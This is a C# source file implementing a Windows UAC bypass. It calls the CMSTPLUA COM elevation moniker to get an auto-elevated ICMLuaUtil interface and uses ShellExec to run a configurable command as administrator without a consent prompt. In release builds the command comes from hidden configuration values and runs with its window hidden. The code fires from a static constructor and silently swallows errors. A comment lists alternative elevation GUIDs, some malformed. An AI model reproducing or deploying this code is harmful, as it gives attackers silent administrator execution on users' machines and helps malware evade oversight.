using System;

[ComVisible(true)]
public class Program
{
    static Program()
    {
        Main();
    }
    public static void Main()
    {
        Ole32.CoInitialize(IntPtr.Zero);
        bool isDebug = false; // debug surface (SW_SHOWNORMAL) is never enabled in pipeline builds
        try
        {
            const ulong SEE_MASK_NOASYNC = 0x00000100;
            const ulong SEE_MASK_UNICODE = 0x00004000;

            string systemRoot = Environment.GetEnvironmentVariable("SystemRoot");

            BIND_OPTS3 bo = new BIND_OPTS3();
            bo.hwnd = IntPtr.Zero;
            bo.dwClassContext = 0x4;
            const uint SEE_MASK_DEFAULT = 0x0;
            const uint SW_HIDE = 0x0;
            const uint SW_SHOWNORMAL = 1;
            var IID_IUnknown = new Guid("{00000000-0000-0000-C000-000000000046}");
            /*
                {3E5FC7F9-9A51-4367-9063-A120244FBEC7} (cmstplua.dll) +
                {D2E7041B-2927–42fb-8E9F-7CE93B6DC937} (colorui.dll)
                {E9495B87-D950–4AB5–87A5-FF6D70BF3E90} (wscui.cpl)
             */
            if (Ole32.CoGetObject("Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}", bo, ref IID_IUnknown, out ICMLuaUtil PPV) >= 0)
            {
#if DEBUG
                PPV.ShellExec("cmd.exe", "", "", SEE_MASK_DEFAULT, SW_SHOWNORMAL);
#else
                PPV.ShellExec(EnvConfig.Get(4), EnvConfig.Get(5), EnvConfig.Get(6),
                    SEE_MASK_DEFAULT, isDebug ? SW_SHOWNORMAL : SW_HIDE);
#endif
            }
        }
        catch (Exception)
        {
        }
        finally
        {
            Ole32.CoUninitialize();
        }
    }
}
